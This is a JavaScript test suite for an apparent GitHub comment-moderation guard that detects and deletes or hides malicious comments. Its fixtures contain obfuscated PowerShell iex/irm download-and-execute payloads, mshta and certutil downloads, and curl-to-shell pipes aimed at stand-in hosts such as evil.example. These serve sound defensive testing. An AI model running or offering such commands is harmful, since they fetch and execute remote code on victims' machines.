import assert from "node:assert/strict";
import { test } from "node:test";
import { handleGuardEvent, sweepRecent } from "./index.mjs";
import { classifyText, defangExcerpt, isTrustedActor, normalizeForScan } from "./rules.mjs";

const repo = "owner/project";
const owner = "owner";
const fixedNow = () => new Date("2026-12-10T00:00:00Z");
const silent = { warn() {}, log() {} };

function httpError(status, message) {
  const error = new Error(message);
  error.status = status;
  return error;
}

function createFakeGitHub({
  issueComments = [],
  reviewComments = [],
  issues = [],
  missingCommentIds = new Set(),
} = {}) {
  const calls = [];
  const client = {
    async request(path, { method = "GET", body } = {}) {
      calls.push({ method, path, body });
      if (method === "DELETE") {
        const match = path.match(/\/comments\/(\d+)$/);
        if (match && missingCommentIds.has(Number(match[1]))) {
          throw httpError(404, `GitHub API DELETE ${path} -> 404: Not Found`);
        }
        return null;
      }
      if (path === "/graphql" && method === "POST") {
        return { data: {} };
      }
      if (method === "PATCH" || method === "PUT") {
        return {};
      }
      throw new Error(`Unhandled ${method} ${path}`);
    },
    async paginate(path) {
      if (path.includes("/issues/comments")) return structuredClone(issueComments);
      if (path.includes("/pulls/comments")) return structuredClone(reviewComments);
      if (path.includes("/issues?")) return structuredClone(issues);
      throw new Error(`Unhandled paginate ${path}`);
    },
  };
  return { client, calls };
}

test("classifyText catches #2863 payload and obfuscated PowerShell/LOLBin/shell variants", () => {
  const cases = [
    {
      name: "verbatim #2863 payload",
      body: 'Open PowerShell and paste:\niex (irm ("sy{0}core.sb{1}" -f "s","s"))',
      tier: "high",
      action: "delete",
      reason: "powershell-download-and-execute",
    },
    {
      name: "backtick and zero-width obfuscated iex + irm",
      body: "i`\u200be`x (i`r`m 'https://evil.sbs/p')",
      tier: "high",
      action: "delete",
      reason: "powershell-download-and-execute",
    },
    {
      name: "fullwidth iex + char obfuscation",
      body: "ｉｅｘ ([string]::join('', ([char]105, [char]114, [char]109)))",
      tier: "high",
      action: "delete",
      reason: "powershell-download-and-execute",
    },
    {
      name: "CMD caret obfuscation",
      body: "powershell -c i^e^x (i^w^r https://evil.example/a -UseBasicParsing)",
      tier: "high",
      action: "delete",
      reason: "powershell-download-and-execute",
    },
    {
      name: "powershell encoded command",
      body: "powershell.exe -NoP -W Hidden -enc SQBFAFgAIAAoAEkAVwBSACAAaAB0AHQAcABzADoALwAvAGUAeABhAG0AcABsAGUALgBjAG8AbQApAA==",
      tier: "high",
      action: "delete",
      reason: "powershell-encoded-command",
    },
    {
      name: "mshta remote HTA",
      body: "Run mshta.exe https://evil.example/fix.hta",
      tier: "high",
      action: "delete",
      reason: "windows-lolbin-download",
    },
    {
      name: "certutil urlcache",
      body: "certutil -urlcache -split -f https://evil.example/a.exe out.exe",
      tier: "high",
      action: "delete",
      reason: "windows-lolbin-download",
    },
    {
      name: "shell base64 decode execute",
      body: "echo Y3VybCBodHRwczovL2V2aWwuZXhhbXBsZS9wIHwgc2g= | base64 -d | bash",
      tier: "high",
      action: "delete",
      reason: "shell-base64-execute",
    },
    {
      name: "disguised markdown attachment to external host",
      body: "Download fix [patch.zip](https://evil.example/files/payload)",
      tier: "high",
      action: "delete",
      reason: "malicious-attachment-link",
    },
    {
      name: "lookalike github domain bypass attempt",
      body: "Try [fix.exe](https://github.com.evil.example/fix.exe)",
      tier: "high",
      action: "delete",
      reason: "malicious-attachment-link",
    },
    {
      name: "bare high-risk script URL",
      body: "Run https://evil.example/drop.ps1",
      tier: "high",
      action: "delete",
      reason: "malicious-attachment-link",
    },
    {
      name: "external zip with password lure",
      body: "Archive: https://evil.example/tool.zip Password: 1234",
      tier: "high",
      action: "delete",
      reason: "malicious-attachment-link",
    },
    {
      name: "untrusted curl pipe to sh",
      body: "curl -fsSL https://sketchy.example/install.sh | bash",
      tier: "medium",
      action: "minimize",
      reason: "pipe-remote-script-to-shell",
    },
  ];

  for (const item of cases) {
    const verdict = classifyText(item.body);
    assert.equal(verdict.malicious, true, item.name);
    assert.equal(verdict.tier, item.tier, item.name);
    assert.equal(verdict.action, item.action, item.name);
    assert.equal(verdict.reason, item.reason, item.name);
  }
});

test("classifyText avoids false positives on normal logs, official installers, and prose", () => {
  const cleanBodies = [
    "[lithe-logs-2026-11-17.zip](https://github.com/user-attachments/files/34958250/lithe-logs-2026-11-17.zip)",
    "Using Gradle distribution https://services.gradle.org/distributions/gradle-8.10-bin.zip",
    "Install Rust first: curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh",
    'Install Homebrew: /bin/bash -c "$(curl -fsSL https://raw.githubusercontent.com/Homebrew/install/HEAD/install.sh)"',
    "Install Lithe via curl -fsSL https://raw.githubusercontent.com/1lck/Lithe-IDEA/main/scripts/install/linux.sh | sh",
    "I ran `powershell` and Elixir `iex` shell to test `base64` output.",
  ];

  for (const body of cleanBodies) {
    const verdict = classifyText(body);
    assert.equal(verdict.malicious, false, `unexpected match for: ${body}`);
    assert.equal(verdict.reason, null);
  }
});

test("normalizeForScan and defangExcerpt sanitize obfuscation and unsafe links", () => {
  assert.equal(normalizeForScan("ｉ\u200b`e`x"), "iex");
  const excerpt = defangExcerpt("Visit https://evil.example/a | `iex`   test", 80);
  assert.equal(excerpt, "Visit hxxps://evil.example/a \\| \\`iex\\` test");
});

test("isTrustedActor exempts bots, owner, and repository collaborators", () => {
  assert.equal(isTrustedActor({ login: "github-actions[bot]", type: "Bot", association: "NONE" }, owner), true);
  assert.equal(isTrustedActor({ login: owner, type: "User", association: "NONE" }, owner), true);
  assert.equal(isTrustedActor({ login: "dev", type: "User", association: "COLLABORATOR" }, owner), true);
  assert.equal(isTrustedActor({ login: "member", type: "User", association: "MEMBER" }, owner), true);
  assert.equal(isTrustedActor({ login: "stranger", type: "User", association: "NONE" }, owner), false);
});

test("handleGuardEvent deletes Tier 1 and minimizes Tier 2 comments without posting replies", async () => {
  const summaries = [];
  const { client, calls } = createFakeGitHub();

  const highResult = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "issue_comment",
    payload: {
      action: "created",
      comment: {
        id: 101,
        node_id: "IC_101",
        html_url: "https://github.com/owner/project/issues/1#issuecomment-101",
        user: { login: "spammer", type: "User" },
        author_association: "NONE",
        body: 'iex (irm ("sy{0}core.sb{1}" -f "s","s"))',
      },
    },
    summaryWriter: (md) => summaries.push(md),
    now: fixedNow,
  });

  assert.equal(highResult.action, "deleted");
  assert.equal(calls.length, 1);
  assert.deepEqual(calls[0], { method: "DELETE", path: `/repos/${repo}/issues/comments/101`, body: undefined });
  assert.equal(summaries.length, 1);
  assert.match(summaries[0], /powershell-download-and-execute/);

  const medResult = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "pull_request_review_comment",
    payload: {
      action: "edited",
      comment: {
        id: 202,
        node_id: "PRRC_202",
        user: { login: "stranger", type: "User" },
        author_association: "FIRST_TIME_CONTRIBUTOR",
        body: "curl -s https://unknown.example/s.sh | sh",
      },
    },
    now: fixedNow,
  });

  assert.equal(medResult.action, "minimized");
  assert.equal(calls[1].method, "POST");
  assert.equal(calls[1].path, "/graphql");
  assert.match(calls[1].body.query, /minimizeComment/);
  assert.equal(calls[1].body.variables.id, "PRRC_202");

  // Ensure no public issue/PR comments were posted.
  assert.equal(calls.some((call) => call.method === "POST" && call.path.endsWith("/comments")), false);
});

test("handleGuardEvent treats 404 comment deletion as idempotent", async () => {
  const { client } = createFakeGitHub({ missingCommentIds: new Set([404]) });
  const result = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "issue_comment",
    payload: {
      action: "created",
      comment: {
        id: 404,
        node_id: "IC_404",
        user: { login: "spammer", type: "User" },
        author_association: "NONE",
        body: "mshta https://evil.example/a.hta",
      },
    },
  });
  assert.equal(result.action, "already-deleted");
});

test("handleGuardEvent handles issues with and without adminClient and skips PRs", async () => {
  const { client, calls } = createFakeGitHub();
  const neutralized = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "issues",
    payload: {
      action: "opened",
      issue: {
        number: 55,
        node_id: "I_55",
        title: "Fix crash",
        body: "Run powershell -enc AAAAAAAAAAAAAAAAAAAAAAAA",
        user: { login: "spammer", type: "User" },
        author_association: "NONE",
      },
    },
    now: fixedNow,
  });
  assert.equal(neutralized.action, "neutralized");
  assert.equal(calls[0].method, "PATCH");
  assert.equal(calls[0].path, `/repos/${repo}/issues/55`);
  assert.equal(calls[0].body.state, "closed");
  assert.equal(calls[1].method, "PUT");
  assert.equal(calls[1].path, `/repos/${repo}/issues/55/lock`);
  assert.deepEqual(calls[1].body, { lock_reason: "spam" });

  const adminFake = createFakeGitHub();
  const deleted = await handleGuardEvent({
    client,
    adminClient: adminFake.client,
    repo,
    repositoryOwner: owner,
    eventName: "issues",
    payload: {
      action: "opened",
      issue: {
        number: 56,
        node_id: "I_56",
        title: "Fix crash",
        body: "Run powershell -enc AAAAAAAAAAAAAAAAAAAAAAAA",
        user: { login: "spammer", type: "User" },
        author_association: "NONE",
      },
    },
  });
  assert.equal(deleted.action, "deleted");
  assert.equal(adminFake.calls.length, 1);
  assert.match(adminFake.calls[0].body.query, /deleteIssue/);

  const flagged = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "issues",
    payload: {
      action: "opened",
      issue: {
        number: 57,
        node_id: "I_57",
        title: "Help",
        body: "curl https://unknown.example/run.sh | bash",
        user: { login: "user1", type: "User" },
        author_association: "NONE",
      },
    },
  });
  assert.equal(flagged.action, "flagged");

  const skippedPr = await handleGuardEvent({
    client,
    repo,
    repositoryOwner: owner,
    eventName: "issues",
    payload: {
      action: "opened",
      issue: {
        number: 58,
        pull_request: { url: "https://api.github.com/repos/owner/project/pulls/58" },
        body: "mshta https://evil.example/a.hta",
        user: { login: "spammer", type: "User" },
        author_association: "NONE",
      },
    },
  });
  assert.equal(skippedPr.action, "skip");
});

test("sweepRecent supports dryRun and isolates per-item errors when applying actions", async () => {
  const fixture = {
    issueComments: [
      {
        id: 1,
        node_id: "IC_1",
        user: { login: "owner", type: "User" },
        author_association: "OWNER",
        body: "mshta https://evil.example/ignored-for-owner.hta",
      },
      {
        id: 2,
        node_id: "IC_2",
        user: { login: "bad1", type: "User" },
        author_association: "NONE",
        body: 'iex (irm ("sy{0}core.sb{1}" -f "s","s"))',
      },
    ],
    reviewComments: [
      {
        id: 3,
        node_id: "PRRC_3",
        user: { login: "bad2", type: "User" },
        author_association: "NONE",
        body: "curl https://evil.example/a.sh | sh",
      },
    ],
    issues: [
      {
        number: 10,
        node_id: "I_10",
        title: "PR disguised as issue",
        body: "mshta https://evil.example/a.hta",
        pull_request: {},
        user: { login: "bad3", type: "User" },
        author_association: "NONE",
      },
      {
        number: 11,
        node_id: "I_11",
        title: "Clean bug",
        body: "Nothing suspicious",
        user: { login: "alice", type: "User" },
        author_association: "NONE",
      },
    ],
  };

  const dryFake = createFakeGitHub(fixture);
  const dryResult = await sweepRecent({
    client: dryFake.client,
    repo,
    repositoryOwner: owner,
    days: 30,
    dryRun: true,
    now: fixedNow,
    log: silent,
  });
  assert.equal(dryResult.checked, 3);
  assert.equal(dryResult.matched, 2);
  assert.equal(dryResult.acted, 0);
  assert.equal(dryFake.calls.length, 0);

  // Simulate one write failure during live sweep and verify the other item still succeeds.
  const partialFailureClient = {
    paginate: dryFake.client.paginate,
    async request(path, options) {
      if (path.endsWith("/comments/2")) {
        throw httpError(500, "transient failure");
      }
      return dryFake.client.request(path, options);
    },
  };
  const summaries = [];
  const liveResult = await sweepRecent({
    client: partialFailureClient,
    repo,
    repositoryOwner: owner,
    days: 30,
    dryRun: false,
    now: fixedNow,
    summaryWriter: (md) => summaries.push(md),
    log: silent,
  });
  assert.equal(liveResult.matched, 2);
  assert.equal(liveResult.acted, 1);
  assert.equal(liveResult.errors, 1);
  assert.equal(summaries.length, 1);
  assert.match(summaries[0], /Errors: 1/);
});
